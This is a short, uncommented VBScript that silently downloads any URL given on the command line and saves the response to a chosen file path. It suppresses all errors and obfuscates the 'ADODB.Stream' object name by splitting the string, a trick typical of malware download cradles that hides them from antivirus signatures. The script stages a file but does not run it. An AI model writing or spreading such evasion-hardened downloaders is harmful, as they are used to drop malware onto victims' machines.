on error resume next

set http = CreateObject("WinHttp.WinHttpRequest.5.1")
http.Open "GET", WScript.Arguments.Item(0), false
http.Send

dim dest_stream
odd = "DOD"
set dest_stream = CreateObject("A"+odd+"B"+".Stream")
dest_stream.Type = 1
dest_stream.Open
dest_stream.Write http.ResponseBody
dest_stream.SaveToFile WScript.Arguments.Item(1), 2
